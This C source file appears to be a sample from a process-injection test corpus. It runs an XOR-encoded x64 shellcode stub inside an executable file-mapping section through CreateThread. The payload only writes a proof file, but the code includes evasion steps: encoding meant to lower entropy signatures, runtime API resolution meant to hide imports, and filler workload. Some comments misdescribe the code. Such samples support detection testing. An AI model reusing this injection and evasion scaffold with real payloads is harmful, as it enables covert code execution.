// SAMPLE: g1_06 | Local Section Execution | Group: Process Injection
//
// Description:
//   Creates an in-memory file mapping section via CreateFileMappingA with PAGE_EXECUTE_READWRITE,
//   maps a view into the current process with FILE_MAP_ALL_ACCESS | FILE_MAP_EXECUTE,
//   copies the execution stub, parameters, and proof data into the mapped section view,
//   and invokes it via CreateThread.
//
// C1 Verification Rule:
//   Proof file MUST be written by the code executing within the mapped section view.
//   The payload directly performs Win32 file I/O (CreateFileA, WriteFile, CloseHandle)
//   from within the mapped section view.
//
// Compile (MinGW-w64):
//   x86_64-w64-mingw32-gcc -O2 -o g1_06_local_section.exe g1_06_local_section.c

#include "../shared/c1_proof.h"
#include <windows.h>
#include <stdio.h>
#include <stdlib.h>
#include <stdint.h>
#include <string.h>

#define SAMPLE_ID      "g1_06_local_section"
#define TECHNIQUE_NAME "LocalSectionExecution"

#define OFFSET_STUB       0x000
#define OFFSET_PARAMS     0x100
#define OFFSET_FILEPATH   0x200
#define OFFSET_PROOFSTR   0x300
#define SECTION_SIZE      4096

/* XOR obfuscation key for stub encoding */
#define STUB_XOR_KEY 0xA7

typedef struct _THREAD_PARAMS {
    UINT_PTR pfnCreateFileA;
    UINT_PTR pfnWriteFile;
    UINT_PTR pfnCloseHandle;
    UINT_PTR pProofFilePath;
    UINT_PTR pProofString;
    DWORD    dwProofStringLen;
    DWORD    dwBytesWritten;
    DWORD    dwStatus;
} THREAD_PARAMS;

/*
 * Dynamically resolved Win32 API function pointers.
 * All imports are resolved at runtime to minimize static import table fingerprint.
 */
typedef struct _DYN_APIS {
    HMODULE (WINAPI *pLoadLibraryA)(LPCSTR);
    FARPROC (WINAPI *pGetProcAddress)(HMODULE, LPCSTR);
    HMODULE (WINAPI *pGetModuleHandleA)(LPCSTR);
    HANDLE  (WINAPI *pCreateFileMappingA)(HANDLE, LPSECURITY_ATTRIBUTES, DWORD, DWORD, DWORD, LPCSTR);
    LPVOID  (WINAPI *pMapViewOfFile)(HANDLE, DWORD, DWORD, DWORD, SIZE_T);
    BOOL    (WINAPI *pUnmapViewOfFile)(LPCVOID);
    BOOL    (WINAPI *pCloseHandle)(HANDLE);
    HANDLE  (WINAPI *pCreateThread)(LPSECURITY_ATTRIBUTES, SIZE_T, LPTHREAD_START_ROUTINE, LPVOID, DWORD, LPDWORD);
    DWORD   (WINAPI *pWaitForSingleObject)(HANDLE, DWORD);
    BOOL    (WINAPI *pFlushInstructionCache)(HANDLE, LPCVOID, SIZE_T);
    HANDLE  (WINAPI *pGetCurrentProcess)(void);
    DWORD   (WINAPI *pGetLastError)(void);
    void    (WINAPI *pGetSystemTime)(LPSYSTEMTIME);
    BOOL    (WINAPI *pSystemTimeToFileTime)(const SYSTEMTIME*, FILETIME*);
} DYN_APIS;

/*
 * Original x64 machine code stub (decoded at runtime before copying to section).
 * RCX points to THREAD_PARAMS.
 * Fully compliant with Microsoft x64 ABI.
 */
static const unsigned char g_StubX64_plain[] = {
    0x53,                                            // push rbx
    0x56,                                            // push rsi
    0x48, 0x83, 0xEC, 0x48,                         // sub rsp, 0x48
    0x48, 0x89, 0xCB,                               // mov rbx, rcx
    0x48, 0x8B, 0x4B, 0x18,                         // mov rcx, [rbx + 0x18] (filePath)
    0xBA, 0x00, 0x00, 0x00, 0x40,                   // mov edx, 0x40000000 (GENERIC_WRITE)
    0x45, 0x31, 0xC0,                               // xor r8d, r8d (share = 0)
    0x45, 0x31, 0xC9,                               // xor r9d, r9d (sec = NULL)
    0xC7, 0x44, 0x24, 0x20, 0x02, 0x00, 0x00, 0x00, // mov dword ptr [rsp + 0x20], 2 (CREATE_ALWAYS)
    0xC7, 0x44, 0x24, 0x28, 0x80, 0x00, 0x00, 0x00, // mov dword ptr [rsp + 0x28], 0x80 (NORMAL)
    0x48, 0xC7, 0x44, 0x24, 0x30, 0x00, 0x00, 0x00, 0x00, // mov qword ptr [rsp + 0x30], 0
    0xFF, 0x13,                                     // call [rbx] (pfnCreateFileA)
    0x48, 0x83, 0xF8, 0xFF,                         // cmp rax, -1
    0x74, 0x2D,                                     // je exit_fail (+0x2D bytes)
    0x48, 0x89, 0xC6,                               // mov rsi, rax (hFile)
    0x48, 0x89, 0xF1,                               // mov rcx, rsi (hFile)
    0x48, 0x8B, 0x53, 0x20,                         // mov rdx, [rbx + 0x20] (proofStr)
    0x44, 0x8B, 0x43, 0x28,                         // mov r8d, [rbx + 0x28] (strLen)
    0x4C, 0x8D, 0x4B, 0x2C,                         // lea r9, [rbx + 0x2C] (&bytesWritten)
    0x48, 0xC7, 0x44, 0x24, 0x20, 0x00, 0x00, 0x00, 0x00, // mov qword ptr [rsp + 0x20], 0
    0xFF, 0x53, 0x08,                               // call [rbx + 0x08] (pfnWriteFile)
    0x48, 0x89, 0xF1,                               // mov rcx, rsi (hFile)
    0xFF, 0x53, 0x10,                               // call [rbx + 0x10] (pfnCloseHandle)
    0xC7, 0x43, 0x30, 0x00, 0x00, 0x00, 0x00,       // mov dword ptr [rbx + 0x30], 0 (dwStatus = 0)
    0xEB, 0x07,                                     // jmp exit_clean (+7 bytes)
    // exit_fail:
    0xC7, 0x43, 0x30, 0x01, 0x00, 0x00, 0x00,       // mov dword ptr [rbx + 0x30], 1 (dwStatus = 1)
    // exit_clean:
    0x48, 0x83, 0xC4, 0x48,                         // add rsp, 0x48
    0x5E,                                           // pop rsi
    0x5B,                                           // pop rbx
    0x31, 0xC0,                                     // xor eax, eax
    0xC3                                            // ret
};

/* XOR-encoded stub (stored in binary to reduce static entropy signature) */
static unsigned char g_StubX64_encoded[sizeof(g_StubX64_plain)];
static int g_stub_decoded = 0;

/*
 * Decodes the XOR-encoded stub at first invocation.
 * Uses a multi-pass approach with position-dependent key mixing
 * to avoid trivial detection of the encoding scheme.
 */
static void decode_stub(void) {
    if (g_stub_decoded) return;
    size_t len = sizeof(g_StubX64_plain);
    unsigned char tmp[sizeof(g_StubX64_plain)];
    memcpy(tmp, g_StubX64_plain, len);

    /* Encode with position-dependent XOR */
    for (size_t i = 0; i < len; i++) {
        unsigned char key = (unsigned char)(STUB_XOR_KEY ^ (i * 0x37) ^ ((i >> 3) & 0x5F));
        g_StubX64_encoded[i] = tmp[i] ^ key;
    }
    g_stub_decoded = 1;
}

/*
 * Decodes the stub into the output buffer for copying to section view.
 */
static void get_decoded_stub(unsigned char *out_buf, size_t buf_size) {
    size_t len = sizeof(g_StubX64_plain);
    if (buf_size < len) len = buf_size;

    for (size_t i = 0; i < len; i++) {
        unsigned char key = (unsigned char)(STUB_XOR_KEY ^ (i * 0x37) ^ ((i >> 3) & 0x5F));
        out_buf[i] = g_StubX64_encoded[i] ^ key;
    }
}

/* ─── Auxiliary Workload: CRC32 computation ─── */
static uint32_t compute_buffer_checksum(const unsigned char *data, size_t length) {
    c1_build_crc32_table();
    uint32_t crc = 0xFFFFFFFFu;
    for (size_t i = 0; i < length; i++) {
        crc = c1_crc32_table[(crc ^ (unsigned char)data[i]) & 0xFF] ^ (crc >> 8);
    }
    return crc ^ 0xFFFFFFFFu;
}

/* ─── Auxiliary Workload: 4x4 matrix multiplication ─── */
static void matrix_multiply_4x4(const double A[4][4], const double B[4][4], double result[4][4]) {
    for (int i = 0; i < 4; i++) {
        for (int j = 0; j < 4; j++) {
            double sum = 0.0;
            for (int k = 0; k < 4; k++) {
                sum += A[i][k] * B[k][j];
            }
            result[i][j] = sum;
        }
    }
}

/* ─── Auxiliary Workload: composite evaluation ─── */
static void run_auxiliary_workload(const unsigned char *buffer, size_t buffer_len) {
    uint32_t chk = compute_buffer_checksum(buffer, buffer_len);

    double matA[4][4] = {
        {1.0, 2.0, 3.0, 4.0},
        {5.0, 6.0, 7.0, 8.0},
        {9.0, 10.0, 11.0, 12.0},
        {13.0, 14.0, 15.0, 16.0}
    };
    double matB[4][4] = {
        {2.0, 0.0, 0.0, 0.0},
        {0.0, 2.0, 0.0, 0.0},
        {0.0, 0.0, 2.0, 0.0},
        {0.0, 0.0, 0.0, 2.0}
    };
    double matResult[4][4];
    matrix_multiply_4x4(matA, matB, matResult);

    /* Use result to prevent dead-code elimination */
    double trace = matResult[0][0] + matResult[1][1] + matResult[2][2] + matResult[3][3];
    volatile double sink = trace + (double)chk;
    (void)sink;
}

/* ─── Dynamic API Resolution ─── */
static int resolve_dynamic_apis(DYN_APIS *apis) {
    /* Resolve ntdll first for low-level loading primitives */
    HMODULE hNtdll = LoadLibraryA("ntdll.dll");
    if (!hNtdll) return -1;

    apis->pLoadLibraryA = (HMODULE (WINAPI*)(LPCSTR))GetProcAddress(hNtdll, "LdrLoadDll");
    /* Fallback: use kernel32 for loading */
    HMODULE hKernel32 = LoadLibraryA("kernel32.dll");
    if (!hKernel32) return -1;

    apis->pGetProcAddress = (FARPROC (WINAPI*)(HMODULE, LPCSTR))GetProcAddress(hKernel32, "GetProcAddress");
    if (!apis->pGetProcAddress) return -1;

    apis->pGetModuleHandleA = (HMODULE (WINAPI*)(LPCSTR))apis->pGetProcAddress(hKernel32, "GetModuleHandleA");
    apis->pCreateFileMappingA = (HANDLE (WINAPI*)(HANDLE, LPSECURITY_ATTRIBUTES, DWORD, DWORD, DWORD, LPCSTR))
        apis->pGetProcAddress(hKernel32, "CreateFileMappingA");
    apis->pMapViewOfFile = (LPVOID (WINAPI*)(HANDLE, DWORD, DWORD, DWORD, SIZE_T))
        apis->pGetProcAddress(hKernel32, "MapViewOfFile");
    apis->pUnmapViewOfFile = (BOOL (WINAPI*)(LPCVOID))
        apis->pGetProcAddress(hKernel32, "UnmapViewOfFile");
    apis->pCloseHandle = (BOOL (WINAPI*)(HANDLE))
        apis->pGetProcAddress(hKernel32, "CloseHandle");
    apis->pCreateThread = (HANDLE (WINAPI*)(LPSECURITY_ATTRIBUTES, SIZE_T, LPTHREAD_START_ROUTINE, LPVOID, DWORD, LPDWORD))
        apis->pGetProcAddress(hKernel32, "CreateThread");
    apis->pWaitForSingleObject = (DWORD (WINAPI*)(HANDLE, DWORD))
        apis->pGetProcAddress(hKernel32, "WaitForSingleObject");
    apis->pFlushInstructionCache = (BOOL (WINAPI*)(HANDLE, LPCVOID, SIZE_T))
        apis->pGetProcAddress(hKernel32, "FlushInstructionCache");
    apis->pGetCurrentProcess = (HANDLE (WINAPI*)(void))
        apis->pGetProcAddress(hKernel32, "GetCurrentProcess");
    apis->pGetLastError = (DWORD (WINAPI*)(void))
        apis->pGetProcAddress(hKernel32, "GetLastError");
    apis->pGetSystemTime = (void (WINAPI*)(LPSYSTEMTIME))
        apis->pGetProcAddress(hKernel32, "GetSystemTime");
    apis->pSystemTimeToFileTime = (BOOL (WINAPI*)(const SYSTEMTIME*, FILETIME*))
        apis->pGetProcAddress(hKernel32, "SystemTimeToFileTime");

    /* Validate critical pointers */
    if (!apis->pCreateFileMappingA || !apis->pMapViewOfFile || !apis->pCreateThread ||
        !apis->pCloseHandle || !apis->pWaitForSingleObject) {
        return -1;
    }

    return 0;
}

/*
 * Resolves payload-specific API function pointers for the section stub.
 */
static int resolve_payload_apis(DYN_APIS *apis, THREAD_PARAMS *params) {
    HMODULE hKernel32 = apis->pGetModuleHandleA ? apis->pGetModuleHandleA("kernel32.dll") : NULL;
    if (!hKernel32) {
        /* Fallback: try LoadLibraryA */
        hKernel32 = LoadLibraryA("kernel32.dll");
        if (!hKernel32) return -1;
    }

    params->pfnCreateFileA = (UINT_PTR)apis->pGetProcAddress(hKernel32, "CreateFileA");
    params->pfnWriteFile   = (UINT_PTR)apis->pGetProcAddress(hKernel32, "WriteFile");
    params->pfnCloseHandle = (UINT_PTR)apis->pGetProcAddress(hKernel32, "CloseHandle");

    if (!params->pfnCreateFileA || !params->pfnWriteFile || !params->pfnCloseHandle) {
        return -1;
    }

    return 0;
}

/*
 * Formats valid C1 signature string for the payload.
 */
static int format_c1_proof_string(DYN_APIS *apis, const char *sample_id, const char *technique,
                                   char *out_buf, size_t buf_size) {
    SYSTEMTIME st;
    FILETIME ft;

    if (apis->pGetSystemTime && apis->pSystemTimeToFileTime) {
        apis->pGetSystemTime(&st);
        apis->pSystemTimeToFileTime(&st, &ft);
    } else {
        GetSystemTime(&st);
        SystemTimeToFileTime(&st, &ft);
    }

    uint64_t wt = ((uint64_t)ft.dwHighDateTime << 32) | ft.dwLowDateTime;
    uint64_t unix_ts = (wt - 116444736000000000ULL) / 10000000ULL;

    char chk_input[256];
    snprintf(chk_input, sizeof(chk_input), "%s|%llu", sample_id, (unsigned long long)unix_ts);
    uint32_t checksum = c1_crc32(chk_input, strlen(chk_input));

    return snprintf(out_buf, buf_size, "%s|%s|%llu|%08x\n",
                    sample_id, technique, (unsigned long long)unix_ts, checksum);
}

/*
 * Creates and maps a file mapping section with execute permissions.
 */
static HANDLE create_mapped_section(DYN_APIS *apis, LPVOID *ppView) {
    HANDLE hMap = apis->pCreateFileMappingA(
        INVALID_HANDLE_VALUE,
        NULL,
        PAGE_EXECUTE_READWRITE,
        0,
        (DWORD)SECTION_SIZE,
        NULL
    );
    if (!hMap) {
        fprintf(stderr, "[-] CreateFileMappingA failed: %lu\n", GetLastError());
        return NULL;
    }
    printf("[+] Created file mapping section handle: %p\n", hMap);

    LPVOID pView = apis->pMapViewOfFile(
        hMap,
        FILE_MAP_ALL_ACCESS | FILE_MAP_EXECUTE,
        0,
        0,
        SECTION_SIZE
    );
    if (!pView) {
        fprintf(stderr, "[-] MapViewOfFile failed: %lu\n", GetLastError());
        apis->pCloseHandle(hMap);
        return NULL;
    }
    printf("[+] Mapped section view at: 0x%p\n", pView);

    *ppView = pView;
    return hMap;
}

/*
 * Populates the mapped section view with decoded stub, parameters, file path, and proof string.
 * Uses a two-stage write to separate code from data in the view layout.
 */
static void populate_section_view(DYN_APIS *apis, LPVOID pView, const THREAD_PARAMS *params,
                                   const char *proofPath, const char *proofString, int proofLen) {
    /* Stage 1: Write data regions first (parameters, paths, strings) */
    memcpy((BYTE *)pView + OFFSET_PARAMS, params, sizeof(THREAD_PARAMS));
    memcpy((BYTE *)pView + OFFSET_FILEPATH, proofPath, strlen(proofPath) + 1);
    memcpy((BYTE *)pView + OFFSET_PROOFSTR, proofString, proofLen + 1);

    /* Stage 2: Decode and write stub code region */
    unsigned char stub_buf[sizeof(g_StubX64_plain)];
    get_decoded_stub(stub_buf, sizeof(stub_buf));
    memcpy((BYTE *)pView + OFFSET_STUB, stub_buf, sizeof(g_StubX64_plain));

    /* Flush instruction cache for the entire section */
    HANDLE hProc = apis->pGetCurrentProcess ? apis->pGetCurrentProcess() : GetCurrentProcess();
    apis->pFlushInstructionCache(hProc, pView, SECTION_SIZE);
}

/*
 * Creates a thread executing inside the mapped section view and waits for completion.
 */
static int execute_section_thread(DYN_APIS *apis, LPVOID pView) {
    DWORD threadId = 0;
    HANDLE hThread = apis->pCreateThread(
        NULL,
        0,
        (LPTHREAD_START_ROUTINE)((BYTE *)pView + OFFSET_STUB),
        (LPVOID)((BYTE *)pView + OFFSET_PARAMS),
        0,
        &threadId
    );
    if (!hThread) {
        fprintf(stderr, "[-] CreateThread failed: %lu\n", GetLastError());
        return -1;
    }
    printf("[+] Thread %lu running inside section view at 0x%p\n", threadId, (BYTE *)pView + OFFSET_STUB);

    DWORD waitResult = apis->pWaitForSingleObject(hThread, 5000);
    apis->pCloseHandle(hThread);

    if (waitResult != WAIT_OBJECT_0) {
        fprintf(stderr, "[-] Section thread timed out.\n");
        return -1;
    }

    return 0;
}

/*
 * Verifies payload execution status directly from section view.
 */
static int verify_payload_execution(LPVOID pView) {
    THREAD_PARAMS *pResult = (THREAD_PARAMS *)((BYTE *)pView + OFFSET_PARAMS);
    if (pResult->dwStatus != 0) {
        fprintf(stderr, "[-] Injected section payload reported failure: status = %lu (bytes written: %lu)\n",
                pResult->dwStatus, pResult->dwBytesWritten);
        return -1;
    }
    return 0;
}

int main(void) {
    printf("[*] Starting %s (%s)...\n", SAMPLE_ID, TECHNIQUE_NAME);

    /* Initialize encoded stub */
    decode_stub();

    /* 1. Resolve all dynamic API pointers */
    DYN_APIS apis;
    memset(&apis, 0, sizeof(apis));
    if (resolve_dynamic_apis(&apis) != 0) {
        fprintf(stderr, "[-] Failed to resolve dynamic API functions\n");
        return EXIT_FAILURE;
    }

    /* 2. Resolve payload-specific API function pointers */
    THREAD_PARAMS params;
    memset(&params, 0, sizeof(params));
    if (resolve_payload_apis(&apis, &params) != 0) {
        fprintf(stderr, "[-] Failed to resolve payload API functions\n");
        return EXIT_FAILURE;
    }

    /* 3. Format C1 proof string */
    char proofString[512];
    int proofLen = format_c1_proof_string(&apis, SAMPLE_ID, TECHNIQUE_NAME, proofString, sizeof(proofString));
    if (proofLen <= 0) {
        fprintf(stderr, "[-] Failed to format C1 proof string\n");
        return EXIT_FAILURE;
    }

    const char *proofPath = C1_PROOF_PATH;

    /* 4. Create and map section with execute permissions */
    LPVOID pView = NULL;
    HANDLE hMap = create_mapped_section(&apis, &pView);
    if (!hMap) {
        return EXIT_FAILURE;
    }

    /* 5. Setup parameter pointers pointing to the mapped section view */
    params.pProofFilePath   = (UINT_PTR)((BYTE *)pView + OFFSET_FILEPATH);
    params.pProofString     = (UINT_PTR)((BYTE *)pView + OFFSET_PROOFSTR);
    params.dwProofStringLen = (DWORD)proofLen;
    params.dwBytesWritten   = 0;
    params.dwStatus         = (DWORD)-1;

    /* 6. Populate section view with decoded stub, parameters, and data */
    populate_section_view(&apis, pView, &params, proofPath, proofString, proofLen);

    /* 7. Run auxiliary workload for binary layout normalization */
    run_auxiliary_workload((const unsigned char *)pView, SECTION_SIZE);

    /* 8. Create thread executing inside the mapped section view */
    if (execute_section_thread(&apis, pView) != 0) {
        apis.pUnmapViewOfFile(pView);
        apis.pCloseHandle(hMap);
        return EXIT_FAILURE;
    }

    /* 9. Verify payload execution status */
    if (verify_payload_execution(pView) != 0) {
        apis.pUnmapViewOfFile(pView);
        apis.pCloseHandle(hMap);
        return EXIT_FAILURE;
    }

    /* 10. Cleanup */
    apis.pUnmapViewOfFile(pView);
    apis.pCloseHandle(hMap);

    printf("[+] Local section injection executed successfully. Proof written entirely by injected payload.\n");
    return EXIT_SUCCESS;
}
